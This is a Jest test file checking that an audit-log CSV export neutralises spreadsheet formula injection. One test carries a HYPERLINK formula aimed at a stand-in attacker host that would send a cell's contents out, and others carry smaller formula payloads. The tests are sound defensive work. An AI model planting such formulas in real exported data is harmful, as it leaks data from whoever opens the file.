import { AuditLogsService } from '../audit-logs.service';

const entry = (over: Record<string, unknown> = {}) => ({
  id: 'log-1',
  timestamp: new Date('2026-12-01T10:00:00.000Z'),
  userId: 'user-1',
  action: 'UPDATE',
  entity: 'Patient',
  entityId: 'pat-1',
  ipAddress: '203.0.113.7',
  userAgent: 'Mozilla/5.0',
  ...over,
});

const exportWith = async (logs: ReturnType<typeof entry>[]) => {
  const prisma = { auditLog: { findMany: jest.fn().mockResolvedValue(logs), count: jest.fn().mockResolvedValue(logs.length) } };
  return new AuditLogsService(prisma as never).exportLogs({}, 'csv', 'branch-1');
};

const HEADER = 'ID,Timestamp,User ID,Action,Entity,Entity ID,IP Address,User Agent';

describe('audit log CSV export', () => {
  it('neutralises a spreadsheet formula carried in the recorded user agent', async () => {
    const csv = await exportWith([entry({ userAgent: '=HYPERLINK("http://evil.test/?c="&A1,"Click")' })]);

    expect(csv.split('\n')).toEqual([
      HEADER,
      `log-1,2026-12-01T10:00:00.000Z,user-1,UPDATE,Patient,pat-1,203.0.113.7,"'=HYPERLINK(""http://evil.test/?c=""&A1,""Click"")"`,
    ]);
  });

  it.each(['+SUM(1+1)', '-2+3', '@SUM(A1)', '\t=1+1', '\r=1+1'])('neutralises %j in every text column', async (payload) => {
    const csv = await exportWith([entry({ userAgent: payload, ipAddress: payload, entityId: payload, action: payload })]);
    const quoted = `"'${payload}"`;

    expect(csv).toBe(`${HEADER}\nlog-1,2026-12-01T10:00:00.000Z,user-1,${quoted},Patient,${quoted},${quoted},${quoted}`);
  });

  it('keeps ordinary entries readable', async () => {
    const csv = await exportWith([entry({ userAgent: 'Mozilla/5.0 (X11, Linux)' })]);

    expect(csv.split('\n')).toEqual([
      HEADER,
      'log-1,2026-12-01T10:00:00.000Z,user-1,UPDATE,Patient,pat-1,203.0.113.7,"Mozilla/5.0 (X11, Linux)"',
    ]);
  });
});
